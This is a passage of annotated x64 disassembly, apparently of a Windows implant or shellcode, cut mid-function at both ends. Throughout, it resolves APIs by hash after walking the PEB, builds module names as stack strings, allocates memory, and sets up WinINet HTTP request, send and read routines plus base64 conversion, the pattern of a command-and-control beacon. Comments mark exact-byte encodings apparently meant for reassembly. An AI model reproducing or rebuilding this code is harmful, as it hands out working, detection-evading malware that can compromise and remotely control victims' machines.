00002049: 4c 89 fa                   mov rdx, r15
0000204c: 4c 89 e1                   mov rcx, r12
0000204f: 41 ff 96 00 02 00 00       call qword ptr [r14 + 0x200]
00002056: 85 c0                      test eax, eax
00002058: 0f 84 02 01 00 00          je 0x2160
0000205e: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
00002062: 85 c0                      test eax, eax
00002064: 0f 84 f6 00 00 00          je 0x2160
0000206a: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
00002073: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
00002077: 44 8d 40 01                lea r8d, [rax + 1]
0000207b: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
0000207f: ba 08 00 00 00             mov edx, 8
00002084: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
0000208b: 48 89 f2                   mov rdx, rsi
0000208e: 49 89 f8                   mov r8, rdi
00002091: 4c 89 f1                   mov rcx, r14
00002094: 48 89 c3                   mov rbx, rax
00002097: 49 8b 86 08 02 00 00       mov rax, qword ptr [r14 + 0x208]
0000209e: 48 c7 84 24 b8 00 00 00 04 00 00 00 mov qword ptr [rsp + 0xb8], 4
000020aa: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
000020b2: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
000020ba: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
000020be: 48 89 9c 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rbx
000020c6: 48 89 84 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rax
000020ce: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
000020d3: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
000020db: e8 e0 f2 ff ff             call 0x13c0
000020e0: 8b 54 24 74                mov edx, dword ptr [rsp + 0x74]
000020e4: 85 d2                      test edx, edx
000020e6: 75 17                      jne 0x20ff
000020e8: 4c 8b 4c 24 60             mov r9, qword ptr [rsp + 0x60]
000020ed: 44 8b 44 24 7c             mov r8d, dword ptr [rsp + 0x7c]
000020f2: 48 89 da                   mov rdx, rbx
000020f5: 4c 89 e1                   mov rcx, r12
000020f8: 41 ff 96 08 02 00 00       call qword ptr [r14 + 0x208]
000020ff: 85 c0                      test eax, eax
00002101: 0f 84 71 03 00 00          je 0x2478
00002107: 8b 84 24 98 00 00 00       mov eax, dword ptr [rsp + 0x98]
0000210e: 85 c0                      test eax, eax
00002110: 0f 84 62 03 00 00          je 0x2478
00002116: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
0000211f: 4c 8b 84 24 88 00 00 00    mov r8, qword ptr [rsp + 0x88]
00002127: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
0000212b: 44 01 e8                   add eax, r13d
0000212e: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
00002132: 4d 85 c0                   test r8, r8
00002135: 0f 85 45 fe ff ff          jne 0x1f80
0000213b: 44 8d 40 02                lea r8d, [rax + 2]
0000213f: ba 08 00 00 00             mov edx, 8
00002144: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
0000214b: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00002153: e9 40 fe ff ff             jmp 0x1f98
00002158: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002160: 4c 8b 7c 24 40             mov r15, qword ptr [rsp + 0x40]
00002165: 49 8b 8e 88 00 00 00       mov rcx, qword ptr [r14 + 0x88]
0000216c: 4d 8b 8e 90 00 00 00       mov r9, qword ptr [r14 + 0x90]
00002173: 48 8b 94 24 88 00 00 00    mov rdx, qword ptr [rsp + 0x88]
0000217b: 48 85 c9                   test rcx, rcx
0000217e: 0f 84 1c 03 00 00          je 0x24a0
00002184: 49 89 d0                   mov r8, rdx
00002187: 4c 89 ca                   mov rdx, r9
0000218a: e8 11 e3 ff ff             call 0x4a0
0000218f: 48 89 c3                   mov rbx, rax
00002192: 48 85 c0                   test rax, rax
00002195: 0f 84 a1 00 00 00          je 0x223c
0000219b: 48 89 c1                   mov rcx, rax
0000219e: e8 0d 15 00 00             call 0x36b0
000021a3: ba 08 00 00 00             mov edx, 8
000021a8: 48 89 c7                   mov rdi, rax
000021ab: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000021b4: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000021b8: 44 8d 47 01                lea r8d, [rdi + 1]
000021bc: 4d 63 c0                   movsxd r8, r8d
000021bf: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000021c3: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
000021ca: 4c 63 c7                   movsxd r8, edi
000021cd: 48 89 da                   mov rdx, rbx
000021d0: 48 89 c1                   mov rcx, rax
000021d3: 48 89 c6                   mov rsi, rax
000021d6: e8 f5 13 00 00             call 0x35d0
000021db: 4c 8b 84 24 88 00 00 00    mov r8, qword ptr [rsp + 0x88]
000021e3: 31 d2                      xor edx, edx
000021e5: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000021ee: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000021f2: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000021f6: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
000021fd: 48 89 f2                   mov rdx, rsi
00002200: 4c 89 f1                   mov rcx, r14
00002203: 4c 8d 84 24 88 00 00 00    lea r8, [rsp + 0x88]
0000220b: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
00002217: e8 14 10 00 00             call 0x3230
0000221c: 49 89 f0                   mov r8, rsi
0000221f: 31 d2                      xor edx, edx
00002221: 41 89 c5                   mov r13d, eax
00002224: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000222d: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002231: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002235: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
0000223c: 48 8b 8c 24 88 00 00 00    mov rcx, qword ptr [rsp + 0x88]
00002244: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
0000224c: 4d 8b 8e c0 00 00 00       mov r9, qword ptr [r14 + 0xc0]
00002253: 45 89 e8                   mov r8d, r13d
00002256: 48 89 ca                   mov rdx, rcx
00002259: e8 52 df ff ff             call 0x1b0
0000225e: 48 8b 84 24 88 00 00 00    mov rax, qword ptr [rsp + 0x88]
00002266: 49 89 86 c8 00 00 00       mov qword ptr [r14 + 0xc8], rax
0000226d: 44 89 e8                   mov eax, r13d
00002270: 49 89 86 d0 00 00 00       mov qword ptr [r14 + 0xd0], rax
00002277: 4c 89 e1                   mov rcx, r12
0000227a: 41 ff 96 10 02 00 00       call qword ptr [r14 + 0x210]
00002281: 48 8b 4c 24 48             mov rcx, qword ptr [rsp + 0x48]
00002286: 41 ff 96 10 02 00 00       call qword ptr [r14 + 0x210]
0000228d: 48 8b 4c 24 68             mov rcx, qword ptr [rsp + 0x68]
00002292: 41 ff 96 10 02 00 00       call qword ptr [r14 + 0x210]
00002299: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000022a2: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000022a6: 4c 8b 84 24 90 00 00 00    mov r8, qword ptr [rsp + 0x90]
000022ae: 31 d2                      xor edx, edx
000022b0: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000022b4: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
000022bb: 4c 8b 44 24 50             mov r8, qword ptr [rsp + 0x50]
000022c0: 31 d2                      xor edx, edx
000022c2: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000022cb: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000022cf: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000022d3: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
000022da: 4d 89 f8                   mov r8, r15
000022dd: 31 d2                      xor edx, edx
000022df: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000022e8: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000022ec: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000022f0: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
000022f7: 4c 8b 44 24 58             mov r8, qword ptr [rsp + 0x58]
000022fc: 31 d2                      xor edx, edx
000022fe: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002307: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000230b: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000230f: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
00002316: 48 8d 65 c8                lea rsp, [rbp - 0x38]
0000231a: 5b                         pop rbx
0000231b: 5e                         pop rsi
0000231c: 5f                         pop rdi
0000231d: 41 5c                      pop r12
0000231f: 41 5d                      pop r13
00002321: 41 5e                      pop r14
00002323: 41 5f                      pop r15
00002325: 5d                         pop rbp
00002326: c3                         ret
00002327: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002330: 48 8b 54 24 58             mov rdx, qword ptr [rsp + 0x58]
00002335: 4c 89 f1                   mov rcx, r14
00002338: 41 89 d8                   mov r8d, ebx
0000233b: 4c 8d 8c 24 90 00 00 00    lea r9, [rsp + 0x90]
00002343: 48 8d b4 24 b0 00 00 00    lea rsi, [rsp + 0xb0]
0000234b: e8 a0 11 00 00             call 0x34f0
00002350: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00002358: e9 9f f6 ff ff             jmp 0x19fc
0000235d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002360: 41 b9 04 00 00 00          mov r9d, 4
00002366: 49 89 d8                   mov r8, rbx
00002369: ba 1f 00 00 00             mov edx, 0x1f
0000236e: 4c 89 e1                   mov rcx, r12
00002371: 41 ff 96 e8 01 00 00       call qword ptr [r14 + 0x1e8]
00002378: e9 be fa ff ff             jmp 0x1e3b
0000237d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002380: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002389: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000238d: 44 8d 04 36                lea r8d, [rsi + rsi]
00002391: ba 08 00 00 00             mov edx, 8
00002396: 48 8d b4 24 b0 00 00 00    lea rsi, [rsp + 0xb0]
0000239e: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000023a2: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
000023a9: c6 84 24 b4 00 00 00 00    mov byte ptr [rsp + 0xb4], 0
000023b1: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
000023b9: 48 89 c1                   mov rcx, rax
000023bc: c7 84 24 b0 00 00 00 25 30 32 78 mov dword ptr [rsp + 0xb0], 0x78323025   ; literal "%02x"
000023c7: 85 db                      test ebx, ebx
000023c9: 0f 84 2d f6 ff ff          je 0x19fc
000023cf: 8d 7b ff                   lea edi, [rbx - 1]
000023d2: 4c 8b 64 24 58             mov r12, qword ptr [rsp + 0x58]
000023d7: 31 db                      xor ebx, ebx
000023d9: 48 8d b4 24 b0 00 00 00    lea rsi, [rsp + 0xb0]
000023e1: eb 08                      jmp 0x23eb
000023e3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000023e8: 48 89 c3                   mov rbx, rax
000023eb: 48 8d 0c 59                lea rcx, [rcx + rbx*2]
000023ef: 45 0f b6 04 1c             movzx r8d, byte ptr [r12 + rbx]
000023f4: 48 89 f2                   mov rdx, rsi
000023f7: 41 ff 96 00 01 00 00       call qword ptr [r14 + 0x100]
000023fe: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00002406: 48 8d 43 01                lea rax, [rbx + 1]
0000240a: 48 39 df                   cmp rdi, rbx
0000240d: 75 d9                      jne 0x23e8
0000240f: e9 e8 f5 ff ff             jmp 0x19fc
00002414: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002418: 48 8b 54 24 58             mov rdx, qword ptr [rsp + 0x58]
0000241d: 4c 89 f1                   mov rcx, r14
00002420: 41 89 d8                   mov r8d, ebx
00002423: 4c 8d 8c 24 90 00 00 00    lea r9, [rsp + 0x90]
0000242b: 48 8d b4 24 b0 00 00 00    lea rsi, [rsp + 0xb0]
00002433: e8 f8 0e 00 00             call 0x3330
00002438: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00002440: e9 b7 f5 ff ff             jmp 0x19fc
00002445: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002448: 4c 8b 6c 24 50             mov r13, qword ptr [rsp + 0x50]
0000244d: 49 8b 9e f8 01 00 00       mov rbx, qword ptr [r14 + 0x1f8]
00002454: 4c 89 e9                   mov rcx, r13
00002457: e8 54 12 00 00             call 0x36b0
0000245c: 4d 89 e9                   mov r9, r13
0000245f: 45 31 c0                   xor r8d, r8d
00002462: 31 d2                      xor edx, edx
00002464: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00002468: 4c 89 e1                   mov rcx, r12
0000246b: ff d3                      call rbx
0000246d: e9 de fa ff ff             jmp 0x1f50
00002472: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002478: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002481: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002485: 4c 8b 7c 24 40             mov r15, qword ptr [rsp + 0x40]
0000248a: 49 89 d8                   mov r8, rbx
0000248d: 31 d2                      xor edx, edx
0000248f: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002493: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
0000249a: e9 c6 fc ff ff             jmp 0x2165
0000249f: 90                         nop
000024a0: 4d 85 c9                   test r9, r9
000024a3: 0f 85 db fc ff ff          jne 0x2184
000024a9: 4c 8d 84 24 98 00 00 00    lea r8, [rsp + 0x98]
000024b1: 4c 89 f1                   mov rcx, r14
000024b4: 48 c7 84 24 98 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x98], 0
000024c0: e8 6b 0d 00 00             call 0x3230
000024c5: 4c 8b 84 24 88 00 00 00    mov r8, qword ptr [rsp + 0x88]
000024cd: 31 d2                      xor edx, edx
000024cf: 41 89 c5                   mov r13d, eax
000024d2: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000024db: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000024df: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000024e3: 41 ff 96 20 01 00 00       call qword ptr [r14 + 0x120]
000024ea: 48 8b 8c 24 98 00 00 00    mov rcx, qword ptr [rsp + 0x98]
000024f2: 48 89 8c 24 88 00 00 00    mov qword ptr [rsp + 0x88], rcx
000024fa: e9 45 fd ff ff             jmp 0x2244
000024ff: 90                         nop
00002500: 49 8b 4e 70                mov rcx, qword ptr [r14 + 0x70]
00002504: 49 8b 9e e8 01 00 00       mov rbx, qword ptr [r14 + 0x1e8]
0000250b: e8 a0 11 00 00             call 0x36b0
00002510: 4d 8b 46 70                mov r8, qword ptr [r14 + 0x70]
00002514: ba 2c 00 00 00             mov edx, 0x2c
00002519: 4c 89 e1                   mov rcx, r12
0000251c: 44 8d 48 01                lea r9d, [rax + 1]
00002520: ff d3                      call rbx
00002522: e9 b0 f8 ff ff             jmp 0x1dd7
00002527: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00002530: 49 8b 4e 68                mov rcx, qword ptr [r14 + 0x68]
00002534: 49 8b 9e e8 01 00 00       mov rbx, qword ptr [r14 + 0x1e8]
0000253b: e8 70 11 00 00             call 0x36b0
00002540: 4d 8b 46 68                mov r8, qword ptr [r14 + 0x68]
00002544: ba 2b 00 00 00             mov edx, 0x2b
00002549: 4c 89 e1                   mov rcx, r12
0000254c: 44 8d 48 01                lea r9d, [rax + 1]
00002550: ff d3                      call rbx
00002552: e9 1a f8 ff ff             jmp 0x1d71
00002557: 90                         nop
00002558: 90                         nop
00002559: 90                         nop
0000255a: 90                         nop
0000255b: 90                         nop
0000255c: 90                         nop
0000255d: 90                         nop
0000255e: 90                         nop
0000255f: 90                         nop
00002560: 55                         push rbp
00002561: 48 89 e5                   mov rbp, rsp
00002564: 41 57                      push r15
00002566: 41 bf 6e 65 00 00          mov r15d, 0x656e
0000256c: 41 56                      push r14
0000256e: 49 89 ce                   mov r14, rcx
00002571: 41 55                      push r13
00002573: 41 bd 6c 6c 00 00          mov r13d, 0x6c6c
00002579: 41 54                      push r12
0000257b: 49 89 d4                   mov r12, rdx
0000257e: ba 77 69 00 00             mov edx, 0x6977
00002583: 57                         push rdi
00002584: bf 6c 6c 00 00             mov edi, 0x6c6c
00002589: 56                         push rsi
0000258a: be 79 70 00 00             mov esi, 0x7079
0000258f: 53                         push rbx
00002590: 44 89 c3                   mov ebx, r8d
00002593: 41 b8 63 72 00 00          mov r8d, 0x7263
00002599: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000259d: 48 81 ec 10 01 00 00       sub rsp, 0x110
000025a4: 66 44 89 84 24 a4 00 00 00 mov word ptr [rsp + 0xa4], r8w
000025ad: 4c 8b 81 d8 00 00 00       mov r8, qword ptr [rcx + 0xd8]
000025b4: 66 89 94 24 98 00 00 00    mov word ptr [rsp + 0x98], dx
000025bc: ba f4 ba fd 45             mov edx, 0x45fdbaf4   ; API hash 0x45fdbaf4 -> RtlExitUserThread
000025c1: e8 4a e0 ff ff             call 0x610
000025c6: 4d 8b 86 e0 00 00 00       mov r8, qword ptr [r14 + 0xe0]
; --- wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) ---
000025cd: ba ab a4 d7 7b             mov edx, 0x7bd7a4ab   ; API hash 0x7bd7a4ab -> WaitForSingleObject
000025d2: 4c 89 f1                   mov rcx, r14
000025d5: 49 89 86 08 01 00 00       mov qword ptr [r14 + 0x108], rax
000025dc: e8 2f e0 ff ff             call 0x610
000025e1: 4d 8b 86 d8 00 00 00       mov r8, qword ptr [r14 + 0xd8]
000025e8: ba 11 15 41 df             mov edx, 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
000025ed: 41 b9 74 2e 00 00          mov r9d, 0x2e74
000025f3: 41 ba 32 2e 00 00          mov r10d, 0x2e32
000025f9: 41 bb 6e 69 00 00          mov r11d, 0x696e
000025ff: 4c 89 f1                   mov rcx, r14
00002602: 66 44 89 8c 24 9e 00 00 00 mov word ptr [rsp + 0x9e], r9w
0000260b: 66 44 89 94 24 aa 00 00 00 mov word ptr [rsp + 0xaa], r10w
00002614: 66 44 89 9c 24 9a 00 00 00 mov word ptr [rsp + 0x9a], r11w
0000261d: 66 89 b4 24 a6 00 00 00    mov word ptr [rsp + 0xa6], si
00002625: 49 89 86 f0 00 00 00       mov qword ptr [r14 + 0xf0], rax
0000262c: c6 84 24 a0 00 00 00 64    mov byte ptr [rsp + 0xa0], 0x64
00002634: c6 84 24 ac 00 00 00 64    mov byte ptr [rsp + 0xac], 0x64
0000263c: e8 cf df ff ff             call 0x610
00002641: 41 b8 01 00 00 00          mov r8d, 1
00002647: 31 d2                      xor edx, edx
00002649: 48 89 c1                   mov rcx, rax
0000264c: 49 89 86 28 01 00 00       mov qword ptr [r14 + 0x128], rax
00002653: e8 78 e7 ff ff             call 0xdd0
00002658: 49 8b 8e 28 01 00 00       mov rcx, qword ptr [r14 + 0x128]
0000265f: 66 41 89 86 78 01 00 00    mov word ptr [r14 + 0x178], ax
00002667: e8 84 e4 ff ff             call 0xaf0
0000266c: 4d 8b 86 d8 00 00 00       mov r8, qword ptr [r14 + 0xd8]
00002673: 4c 89 f1                   mov rcx, r14
00002676: ba 97 ed 11 d8             mov edx, 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
0000267b: 66 89 bc 24 a1 00 00 00    mov word ptr [rsp + 0xa1], di
00002683: 48 8d 7c 24 7c             lea rdi, [rsp + 0x7c]
00002688: 66 44 89 ac 24 ad 00 00 00 mov word ptr [rsp + 0xad], r13w
00002691: 4c 8d ac 24 b0 00 00 00    lea r13, [rsp + 0xb0]
00002699: 49 89 86 88 01 00 00       mov qword ptr [r14 + 0x188], rax
000026a0: c6 84 24 a3 00 00 00 00    mov byte ptr [rsp + 0xa3], 0
000026a8: c6 84 24 af 00 00 00 00    mov byte ptr [rsp + 0xaf], 0
000026b0: e8 5b df ff ff             call 0x610
000026b5: 4d 8b 86 d8 00 00 00       mov r8, qword ptr [r14 + 0xd8]
000026bc: ba 18 d4 5c cf             mov edx, 0xcf5cd418   ; API hash 0xcf5cd418 -> RtlReAllocateHeap
000026c1: 4c 89 f1                   mov rcx, r14
000026c4: 49 89 86 10 01 00 00       mov qword ptr [r14 + 0x110], rax
000026cb: e8 40 df ff ff             call 0x610
000026d0: 4d 8b 86 e0 00 00 00       mov r8, qword ptr [r14 + 0xe0]
000026d7: ba c1 6b 84 96             mov edx, 0x96846bc1   ; API hash 0x96846bc1 -> LoadLibraryA
000026dc: 4c 89 f1                   mov rcx, r14
000026df: 49 89 86 18 01 00 00       mov qword ptr [r14 + 0x118], rax
000026e6: e8 25 df ff ff             call 0x610
000026eb: ba 74 33 00 00             mov edx, 0x3374
000026f0: 49 89 f8                   mov r8, rdi
000026f3: 4c 89 f1                   mov rcx, r14
000026f6: 66 44 89 bc 24 9c 00 00 00 mov word ptr [rsp + 0x9c], r15w
000026ff: 4c 8d bc 24 98 00 00 00    lea r15, [rsp + 0x98]
00002707: 66 89 94 24 a8 00 00 00    mov word ptr [rsp + 0xa8], dx
0000270f: 4c 89 ea                   mov rdx, r13
00002712: 49 89 86 f8 00 00 00       mov qword ptr [r14 + 0xf8], rax
00002719: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00002721: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00002729: 48 c7 84 24 b8 00 00 00 01 00 00 00 mov qword ptr [rsp + 0xb8], 1
00002735: 4c 89 bc 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r15
0000273d: e8 7e ec ff ff             call 0x13c0
00002742: 49 89 f8                   mov r8, rdi
00002745: 4c 89 f1                   mov rcx, r14
00002748: 4c 89 ea                   mov rdx, r13
0000274b: 48 c7 84 24 b8 00 00 00 01 00 00 00 mov qword ptr [rsp + 0xb8], 1
00002757: 48 89 c6                   mov rsi, rax
0000275a: 49 8b 86 f8 00 00 00       mov rax, qword ptr [r14 + 0xf8]
00002761: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00002769: 48 8d 84 24 a4 00 00 00    lea rax, [rsp + 0xa4]
00002771: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
00002776: 48 89 84 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rax
0000277e: e8 3d ec ff ff             call 0x13c0
00002783: 8b 4c 24 7c                mov ecx, dword ptr [rsp + 0x7c]
00002787: 48 89 c7                   mov rdi, rax
0000278a: 85 c9                      test ecx, ecx
0000278c: 75 1c                      jne 0x27aa
0000278e: 4c 89 f9                   mov rcx, r15
00002791: 41 ff 96 f8 00 00 00       call qword ptr [r14 + 0xf8]
00002798: 48 8b 4c 24 68             mov rcx, qword ptr [rsp + 0x68]
0000279d: 48 89 c6                   mov rsi, rax
000027a0: 41 ff 96 f8 00 00 00       call qword ptr [r14 + 0xf8]
000027a7: 48 89 c7                   mov rdi, rax
000027aa: 49 89 f0                   mov r8, rsi
000027ad: ba c1 71 82 3a             mov edx, 0x3a8271c1   ; API hash 0x3a8271c1 -> InternetOpenA
000027b2: 4c 89 f1                   mov rcx, r14
000027b5: e8 56 de ff ff             call 0x610
000027ba: 49 89 f0                   mov r8, rsi
000027bd: ba 76 11 4b 4d             mov edx, 0x4d4b1176   ; API hash 0x4d4b1176 -> InternetConnectA
000027c2: 4c 89 f1                   mov rcx, r14
000027c5: 49 89 86 d0 01 00 00       mov qword ptr [r14 + 0x1d0], rax
000027cc: e8 3f de ff ff             call 0x610
000027d1: 49 89 f0                   mov r8, rsi
000027d4: ba 94 45 5d 81             mov edx, 0x815d4594   ; API hash 0x815d4594 -> HttpOpenRequestA
000027d9: 4c 89 f1                   mov rcx, r14
000027dc: 49 89 86 d8 01 00 00       mov qword ptr [r14 + 0x1d8], rax
000027e3: e8 28 de ff ff             call 0x610
000027e8: 49 89 f0                   mov r8, rsi
000027eb: ba 9d 0e 85 4e             mov edx, 0x4e850e9d   ; API hash 0x4e850e9d -> InternetSetOptionA
000027f0: 4c 89 f1                   mov rcx, r14
000027f3: 49 89 86 e0 01 00 00       mov qword ptr [r14 + 0x1e0], rax
000027fa: e8 11 de ff ff             call 0x610
000027ff: 49 89 f0                   mov r8, rsi
00002802: ba 00 e2 bf f4             mov edx, 0xf4bfe200   ; API hash 0xf4bfe200 -> HttpAddRequestHeadersA
00002807: 4c 89 f1                   mov rcx, r14
0000280a: 49 89 86 e8 01 00 00       mov qword ptr [r14 + 0x1e8], rax
00002811: e8 fa dd ff ff             call 0x610
00002816: 49 89 f0                   mov r8, rsi
00002819: ba 45 50 85 ec             mov edx, 0xec855045   ; API hash 0xec855045 -> HttpSendRequestA
0000281e: 4c 89 f1                   mov rcx, r14
00002821: 49 89 86 f0 01 00 00       mov qword ptr [r14 + 0x1f0], rax
00002828: e8 e3 dd ff ff             call 0x610
0000282d: 49 89 f0                   mov r8, rsi
00002830: ba 53 e1 56 f7             mov edx, 0xf756e153   ; API hash 0xf756e153 -> InternetQueryDataAvailable
00002835: 4c 89 f1                   mov rcx, r14
00002838: 49 89 86 f8 01 00 00       mov qword ptr [r14 + 0x1f8], rax
0000283f: e8 cc dd ff ff             call 0x610
00002844: 49 89 f0                   mov r8, rsi
00002847: ba 24 5b b9 00             mov edx, 0xb95b24   ; API hash 0x00b95b24 -> InternetReadFile
0000284c: 4c 89 f1                   mov rcx, r14
0000284f: 49 89 86 00 02 00 00       mov qword ptr [r14 + 0x200], rax
00002856: e8 b5 dd ff ff             call 0x610
0000285b: 49 89 f0                   mov r8, rsi
0000285e: ba c8 0a 9b ce             mov edx, 0xce9b0ac8   ; API hash 0xce9b0ac8 -> InternetCloseHandle
00002863: 4c 89 f1                   mov rcx, r14
00002866: 49 89 86 08 02 00 00       mov qword ptr [r14 + 0x208], rax
0000286d: e8 9e dd ff ff             call 0x610
00002872: 49 89 f8                   mov r8, rdi
00002875: ba 8a e2 cf 62             mov edx, 0x62cfe28a   ; API hash 0x62cfe28a -> CryptStringToBinaryA
0000287a: 4c 89 f1                   mov rcx, r14
0000287d: 49 89 86 10 02 00 00       mov qword ptr [r14 + 0x210], rax
00002884: e8 87 dd ff ff             call 0x610
00002889: 49 89 f8                   mov r8, rdi
0000288c: ba a7 d2 d2 0f             mov edx, 0xfd2d2a7   ; API hash 0x0fd2d2a7 -> CryptBinaryToStringA
00002891: 4c 89 f1                   mov rcx, r14
00002894: 49 89 86 18 02 00 00       mov qword ptr [r14 + 0x218], rax
0000289b: 48 8d bc 24 80 00 00 00    lea rdi, [rsp + 0x80]
000028a3: e8 68 dd ff ff             call 0x610
000028a8: 44 8d 43 01                lea r8d, [rbx + 1]
000028ac: ba 08 00 00 00             mov edx, 8
000028b1: 49 89 86 20 02 00 00       mov qword ptr [r14 + 0x220], rax
000028b8: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000028c1: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000028c5: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000028c9: 41 ff 96 10 01 00 00       call qword ptr [r14 + 0x110]
000028d0: 4c 89 e1                   mov rcx, r12
000028d3: 44 8d 43 f8                lea r8d, [rbx - 8]
000028d7: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
000028df: 48 89 c6                   mov rsi, rax
000028e2: 89 d8                      mov eax, ebx
000028e4: 49 8d 44 04 f8             lea rax, [r12 + rax - 8]
000028e9: 48 89 f2                   mov rdx, rsi
000028ec: 49 89 c1                   mov r9, rax
000028ef: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
000028f4: e8 b7 d8 ff ff             call 0x1b0
000028f9: 41 89 d9                   mov r9d, ebx
000028fc: 49 89 f0                   mov r8, rsi
000028ff: 48 89 fa                   mov rdx, rdi
00002902: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
0000290a: 4c 89 f1                   mov rcx, r14
0000290d: c7 84 24 80 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x80], 0
00002918: e8 83 da ff ff             call 0x3a0
0000291d: 41 89 d9                   mov r9d, ebx
00002920: 49 89 f0                   mov r8, rsi
00002923: 48 89 fa                   mov rdx, rdi
00002926: c7 44 24 20 7c 00 00 00    mov dword ptr [rsp + 0x20], 0x7c
0000292e: 4c 89 f1                   mov rcx, r14
00002931: 49 89 46 60                mov qword ptr [r14 + 0x60], rax
00002935: e8 66 da ff ff             call 0x3a0
0000293a: 41 89 d9                   mov r9d, ebx
0000293d: 49 89 f0                   mov r8, rsi
00002940: 48 89 fa                   mov rdx, rdi
